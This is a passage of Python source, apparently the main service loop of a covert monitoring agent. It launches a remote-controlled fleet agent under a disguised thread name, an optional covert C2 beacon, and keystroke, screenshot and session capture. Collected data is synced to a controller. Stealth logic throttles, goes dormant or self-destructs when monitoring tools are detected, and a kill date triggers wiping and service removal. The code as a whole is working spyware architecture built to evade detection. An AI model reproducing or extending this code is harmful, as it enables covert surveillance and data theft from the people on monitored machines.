                agent_cfg.setdefault("platform", f"{os_label} {os_release}".strip())
                if agent_id:
                    agent_cfg.setdefault("agent_id", agent_id)
                agent_cfg["payload_id"] = config.get("payload_id", "")
                agent_cfg["campaign"] = config.get("campaign", "") or ""
                agent_cfg["enrollment_key"] = (
                    agent_cfg.get("enrollment_key") or config.get("enrollment_key", "") or ""
                )
                agent_cfg["global_config"] = config
                agent_cfg["hot_switch"] = hot_switch
                agent_cfg["runtime_overrides"] = runtime_overrides
                agent_cfg["harvest_scheduler"] = harvest_scheduler
                agent_cfg["session_recorder"] = session_recorder
                agent_cfg["adaptive_engine"] = adaptive_engine
                agent_cfg["resource_manager"] = resource_manager
                agent_cfg["screenshot_capture"] = screenshot_capture
                agent_cfg["stealth"] = stealth
                fleet_agent = FleetAgent(agent_cfg)
                agent = fleet_agent

                def _run_fleet() -> None:
                    loop = _aio.new_event_loop()
                    _aio.set_event_loop(loop)

                    async def _serve_fleet() -> None:
                        await agent.start()
                        while agent.running:
                            await _aio.sleep(0.5)
                        await agent.stop()

                    try:
                        loop.run_until_complete(_serve_fleet())
                    except Exception as exc:
                        logger.debug("Fleet agent stopped: %s", exc)
                    finally:
                        loop.close()

                fleet_thread = threading.Thread(
                    target=_run_fleet,
                    name="EventDispatch",  # innocuous thread name
                    daemon=True,
                )
                fleet_thread.start()
                logger.info(
                    "Fleet agent started (controller: %s)",
                    agent_cfg.get("controller_url", "")[:50],
                )
            except Exception as exc:
                logger.warning("Failed to start fleet agent: %s", exc)
                fleet_agent = None

        # --- C2 beacon (optional covert channel) ---
        c2_cfg = config.get("c2", {}) if isinstance(config, dict) else {}
        if bool(c2_cfg.get("enabled", False)):
            try:
                from c2.beacon import C2Beacon

                handlers = fleet_agent.command_handlers if fleet_agent is not None else {}
                c2_beacon = C2Beacon(
                    config,
                    command_handlers=handlers,
                    agent_id=agent_id or "",
                )
                c2_beacon.start()
                logger.info("C2 beacon started (method=%s)", c2_cfg.get("method", "dns"))
            except Exception as exc:
                logger.warning("Failed to start C2 beacon: %s", exc)
                c2_beacon = None

        # --- Graceful shutdown handler ---
        shutdown = GracefulShutdown()

        # --- Start all captures ---
        for cap in captures:
            try:
                cap.start()
                logger.info("Started: %s", cap)
            except Exception as e:
                logger.error("Failed to start %s: %s", cap, e)

        # Notify systemd if applicable.
        try:
            from service.linux_systemd import sd_notify

            sd_notify("READY=1")
        except Exception:
            pass

        # --- Main loop ---
        report_interval = settings.get("general.report_interval", 30)
        report_interval_ref = {"value": float(report_interval)}

        def _set_report_interval(value: float) -> None:
            report_interval_ref["value"] = max(1.0, float(value))

        # --- Hot-switch listeners ---
        def _on_report_interval_change(_old: dict, new: dict) -> bool:
            try:
                value = (new.get("general", {}) or {}).get("report_interval")
                if value is not None:
                    _set_report_interval(float(value))
                return True
            except Exception:
                return False

        hot_switch.on_change("general.report_interval", _on_report_interval_change)
        hot_switch.on_change(
            "capture.*", lambda old, new: _apply_capture_change(captures, old, new)
        )
        hot_switch.on_change(
            "harvest.*",
            lambda old, new: _apply_harvest_change(harvest_scheduler, old, new),
        )

        def _on_adaptive_change(_old: dict, new: dict) -> bool:
            try:
                adaptive_engine.update_config(new.get("adaptive", {}) or {})
                return True
            except Exception as exc:
                logger.warning("Adaptive config update failed: %s", exc)
                return False

        def _on_resources_change(_old: dict, new: dict) -> bool:
            try:
                resource_manager.update_config(new.get("resources", {}) or {})
                if screenshot_capture is not None and hasattr(
                    screenshot_capture, "set_resource_manager"
                ):
                    screenshot_capture.set_resource_manager(
                        resource_manager if resource_manager.enabled else None
                    )
                return True
            except Exception as exc:
                logger.warning("Resource config update failed: %s", exc)
                return False

        def _on_stealth_change(_old: dict, new: dict) -> bool:
            try:
                if screenshot_capture is not None and hasattr(
                    screenshot_capture, "set_stealth_config"
                ):
                    screenshot_capture.set_stealth_config(new.get("stealth", {}) or {})
                return True
            except Exception as exc:
                logger.warning("Stealth config update failed: %s", exc)
                return False

        hot_switch.on_change("adaptive.*", _on_adaptive_change)
        hot_switch.on_change("resources.*", _on_resources_change)
        hot_switch.on_change("stealth.*", _on_stealth_change)

        if rules_enabled:
            rule_engine = RuleEngine(config, captures, _set_report_interval)
            logger.info("Rule engine enabled (rules: %s)", settings.get("rules.path"))

        # --- Subscribe components to EventBus ---
        # Rule engine handles all event types
        if rule_engine is not None:

            def _rule_engine_handler(event: dict[str, Any]) -> None:
                try:
                    rule_engine.process_events([event])
                except Exception as exc:
                    logger.error("Rule engine handler failed: %s", exc)

            event_bus.subscribe("*", _rule_engine_handler)
            logger.debug("Rule engine subscribed to all events")

        # Biometrics only needs keystroke events
        # Use a mutable container so the closure captures the reference to the container,
        # not the list itself. This prevents the bug where reassigning biometrics_buffer
        # would leave the closure appending to the old list.
        # A lock protects against race conditions when EventBus handlers may be invoked
        # from different threads simultaneously accessing the buffer.
        biometrics_buffer_ref = {"buffer": biometrics_buffer}
        biometrics_lock = threading.Lock()
        if biometrics_enabled:

            def _biometrics_handler(event: dict[str, Any]) -> None:
                if event.get("type") == "keystroke_timing":
                    with biometrics_lock:
                        biometrics_buffer_ref["buffer"].append(event)

            event_bus.subscribe("keystroke", _biometrics_handler)
            event_bus.subscribe("keystroke_timing", _biometrics_handler)
            logger.debug("Biometrics subscribed to keystroke events")

        # Profiler tracks window/app events
        if profiler_tracker is not None:

            def _profiler_handler(event: dict[str, Any]) -> None:
                try:
                    profiler_tracker.process_batch([event])
                except Exception as exc:
                    logger.error("Profiler handler failed: %s", exc)

            event_bus.subscribe("window", _profiler_handler)
            event_bus.subscribe("app_focus", _profiler_handler)
            logger.debug("Profiler subscribed to window events")
        logger.info("Entering main loop (report interval: %ds)", report_interval)

        if args.dry_run:
            logger.info("DRY RUN mode — data will be captured but not sent")

        last_report = 0.0
        last_kill_check = 0.0
        last_activity_ts = time.time()
        event_timestamps: list[float] = []
        try:
            while not shutdown.requested:
                time.sleep(0.2)

                if fleet_agent is not None and not getattr(fleet_agent, "running", True):
                    logger.info("Fleet agent requested shutdown; stopping")
                    break

                # --- Stealth: detection-awareness response ---
                if stealth.enabled:
                    if stealth.detection.should_self_destruct():
                        logger.warning("Stealth: self-destruct triggered by detection")
                        break
                    if stealth.detection.should_pause():
                        # Go dormant — sleep longer and skip this iteration
                        stealth.resource_profiler.idle_sleep()
                        continue
                    # Enforce CPU ceiling
                    stealth.resource_profiler.enforce_cpu_ceiling()

                now = time.time()

                # --- Adaptive capture policy (evaluated each loop iteration) ---
                if adaptive_engine.enabled:
                    cutoff = now - 5.0
                    event_timestamps[:] = [ts for ts in event_timestamps if ts >= cutoff]
                    events_per_second = len(event_timestamps) / 5.0
                    policy = adaptive_engine.evaluate(
                        activity=ActivitySnapshot(
                            events_per_second=events_per_second,
                            idle_seconds=max(0.0, now - last_activity_ts),
                            typing_burst=events_per_second >= 5.0,
                        )
                    )
                    if screenshot_capture is not None and hasattr(
                        screenshot_capture, "set_adaptive_policy"
                    ):
                        screenshot_capture.set_adaptive_policy(policy)
                elif screenshot_capture is not None and hasattr(
                    screenshot_capture, "set_adaptive_policy"
                ):
                    screenshot_capture.set_adaptive_policy(None)

                # Discard buffers for captures paused via capture_stop
                for cap in captures:
                    cap_name = getattr(cap, "capture_name", None)
                    if (
                        cap_name
                        and runtime_overrides.get(cap_name) is False
                        and hasattr(cap, "collect")
                    ):
                        with contextlib.suppress(Exception):
                            cap.collect()

                # --- Kill date check (~every 60 s) ---
                if now - last_kill_check >= 60:
                    last_kill_check = now
                    if _kill_date_passed(config, now):
                        logger.warning("Kill date reached; executing self-destruct")
                        sd_cfg = config.get("self_destruct", {}) or {}
                        execute_self_destruct(
                            config,
                            secure_wipe=bool(sd_cfg.get("secure_wipe", False)),
                            remove_service=bool(sd_cfg.get("remove_service", True)),
                            remove_program=bool(sd_cfg.get("remove_program", False)),
                        )
                        break

                # --- Remote sleep command ---
                if fleet_agent is not None and getattr(fleet_agent, "_sleep_until", 0.0) > now:
                    continue

                effective_interval = report_interval_ref["value"]
                if stealth.enabled:
                    effective_interval = stealth.resource_profiler.jittered_interval(
                        effective_interval
                    )
                    # Throttle: double interval when monitoring tools detected
                    if stealth.detection.should_throttle():
                        effective_interval *= 2.0
                if now - last_report < effective_interval:
                    continue
                last_report = now

                # Collect from all captures
                collected: list[dict[str, Any]] = []
                for cap in captures:
                    cap_name = getattr(cap, "capture_name", None)
                    if cap_name and runtime_overrides.get(cap_name) is False:
                        continue
                    budget_name = cap_name or cap.__class__.__name__.lower()
                    try:
                        if resource_manager.enabled:
                            with resource_manager.budget(budget_name) as budget:
                                if budget is None:
                                    logger.debug("Skipping %s: resource budget paused", budget_name)
                                    continue
                                collected.extend(cap.collect())
                        else:
                            collected.extend(cap.collect())
                    except Exception as exc:
                        logger.error("Collect failed for %s: %s", cap, exc)

                if collected:
                    last_activity_ts = now
                    event_timestamps.extend([now] * min(len(collected), 200))

                if pipeline is not None and collected:
                    collected = pipeline.process_batch(collected)

                if agent_id:
                    for item in collected:
                        if isinstance(item, dict):
                            item.setdefault("agent_id", agent_id)

                # Publish events through EventBus for decoupled routing to subscribers
                # (rule_engine, biometrics, profiler are already subscribed above)
                if collected:
                    for event in collected:
                        event_type = event.get("type", "unknown")
                        event_bus.publish(event_type, event)

                # Session recorder: record events and check idle screenshots
                active_recorder = session_recorder
                if active_recorder is None and fleet_agent is not None:
                    active_recorder = getattr(fleet_agent, "session_recorder", None)
                if active_recorder is not None:
                    for event in collected:
                        try:
                            active_recorder.record_event(event)
                        except Exception as exc:
                            logger.debug("Session recorder event failed: %s", exc)
                    try:
                        active_recorder.check_idle()
                    except Exception as exc:
                        logger.debug("Session recorder idle check failed: %s", exc)

                # Biometrics profile generation (triggered when buffer reaches sample_size)
                # Note: keystroke events are routed to biometrics_buffer via EventBus subscriber
                if biometrics_enabled:
                    # Use lock to safely access and modify the buffer
                    # This prevents race conditions with the EventBus handler
                    sample = None
                    with biometrics_lock:
                        current_buffer = biometrics_buffer_ref["buffer"]
                        if len(current_buffer) >= biometrics_sample_size:
                            sample = current_buffer[:biometrics_sample_size]
                            # Mutate the container's buffer reference instead of reassigning
                            # the outer variable, so the closure continues using the same list
                            biometrics_buffer_ref["buffer"] = current_buffer[
                                biometrics_sample_size:
                            ]
                    # Process outside the lock to avoid holding it during expensive operations
                    if sample is not None:
                        try:
                            profile = biometrics_analyzer.generate_profile(sample)
                            if biometrics_store and sqlite_store is not None:
                                try:
                                    sqlite_store.insert_profile(profile.to_dict())
                                except Exception as exc:
                                    logger.error("Failed to store biometrics profile: %s", exc)
                            profile_event = {
                                "type": "biometrics_profile",
                                "data": profile.to_dict(),
                                "timestamp": time.time(),
                            }
                            if biometrics_store:
                                collected.append(profile_event)
                        except Exception as exc:
                            logger.error("Biometrics analysis failed: %s", exc)

                if (
                    profiler_tracker is not None
                    and profiler_scorer is not None
                    and profiler_emit_interval is not None
                    and now - profiler_last_emit >= profiler_emit_interval
                ):
                    try:
                        daily_profile = profiler_scorer.build_daily_profile(
                            profiler_tracker,
                            now_ts=now,
                        )
                        if daily_profile is not None:
                            if profiler_store and sqlite_store is not None:
                                try:
                                    sqlite_store.insert_app_profile(daily_profile.to_dict())
                                except Exception as exc:
                                    logger.error("Failed to store app usage profile: %s", exc)
                            profile_event = {
                                "type": "app_usage_profile",
                                "data": daily_profile.to_dict(),
                                "timestamp": now,
                            }
                            if profiler_store:
                                collected.append(profile_event)
                    except Exception as exc:
                        logger.error("Profiler scoring failed: %s", exc)
                    profiler_last_emit = now

                if sqlite_store is not None:
                    if storage_backend == "sqlite":
                        sqlite_items = collected
                        queue_items: list[dict[str, Any]] = []
                    else:
                        sqlite_items = [i for i in collected if i.get("route") == "sqlite"]
                        queue_items = [i for i in collected if i.get("route") != "sqlite"]

                    for item in sqlite_items:
                        data_str = _serialize_capture_data(item)
                        file_path = item.get("path") or item.get("file_path") or ""
                        file_size = item.get("size", 0) or 0
                        if file_path and not file_size:
                            try:
                                file_size = Path(file_path).stat().st_size
                            except OSError:
                                file_size = 0
                        try:
                            sqlite_store.insert(
                                item.get("type", "unknown"),
                                data=data_str,
                                file_path=file_path,
                                file_size=file_size,
                                agent_id=item.get("agent_id") or agent_id,
                            )
                        except Exception as exc:
                            logger.warning("sqlite_store.insert() failed: %s", exc)

                    if queue_items:
                        queue.enqueue_many(queue_items)

                    # ── Sync: use SyncEngine if available, else fallback ──
                    if sync_engine is not None:
                        # SyncEngine handles batching, retry, checkpointing, and
                        # marking sent internally — single call replaces the old
                        # get_pending → send → mark_sent pipeline.
                        sync_engine.process_pending()
                    else:
                        pending_rows = sqlite_store.get_pending(limit=batch_size)
                        batch_items, batch_ids = _items_from_sqlite(pending_rows)
                        if batch_items:
                            _legacy_sync(
                                batch_items,
                                batch_ids,
                                transport,
                                breaker,
                                sqlite_store,
                                queue,
                                storage_manager,
                                config,
                                sys_info,
                                data_dir,
                                e2e_protocol,
                                args,
                            )
                else:
                    if collected:
                        queue.enqueue_many(collected)
                    batch_items = queue.drain(batch_size=batch_size)
                    batch_ids = []

                    if batch_items:
                        _legacy_sync(
                            batch_items,
                            batch_ids,
                            transport,
                            breaker,
                            sqlite_store,
                            queue,
                            storage_manager,
                            config,
                            sys_info,
                            data_dir,
                            e2e_protocol,
                            args,
                        )

        except KeyboardInterrupt:
            logger.info("KeyboardInterrupt received")

    finally:
        # --- Shutdown (guaranteed cleanup) ---
        logger.info("Shutting down...")

        if c2_beacon is not None:
            with contextlib.suppress(Exception):
                c2_beacon.stop()

        if harvest_scheduler is not None:
            with contextlib.suppress(Exception):
                harvest_scheduler.stop()

        if session_recorder is not None:
            with contextlib.suppress(Exception):
                if session_recorder.is_recording:
                    session_recorder.stop_session()
        if session_store is not None:
            with contextlib.suppress(Exception):
                session_store.close()

        # Stop fleet agent and join its thread
        if fleet_agent is not None:
            with contextlib.suppress(Exception):
                fleet_agent.request_shutdown()
        if fleet_thread is not None:
            with contextlib.suppress(Exception):
                fleet_thread.join(timeout=5)

        # Stop stealth subsystems
        if stealth.enabled:
            stealth.stop()

        for cap in captures:
            try:
                cap.stop()
                logger.info("Stopped: %s", cap)
            except Exception as e:
                logger.error("Failed to stop %s: %s", cap, e)

        if pid_lock:
            pid_lock.release()

        if sync_engine is not None:
            with contextlib.suppress(Exception):
                sync_engine.stop()

        if sqlite_store is not None:
            sqlite_store.close()

        with contextlib.suppress(Exception):
            transport.disconnect()

    # Handle self-destruct if triggered by detection awareness
    if stealth.enabled and stealth.detection.should_self_destruct():
        sd_config = settings.as_dict()
        execute_self_destruct(sd_config, secure_wipe=True, remove_service=True)

    shutdown.restore()
    logger.info("Service stopped.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
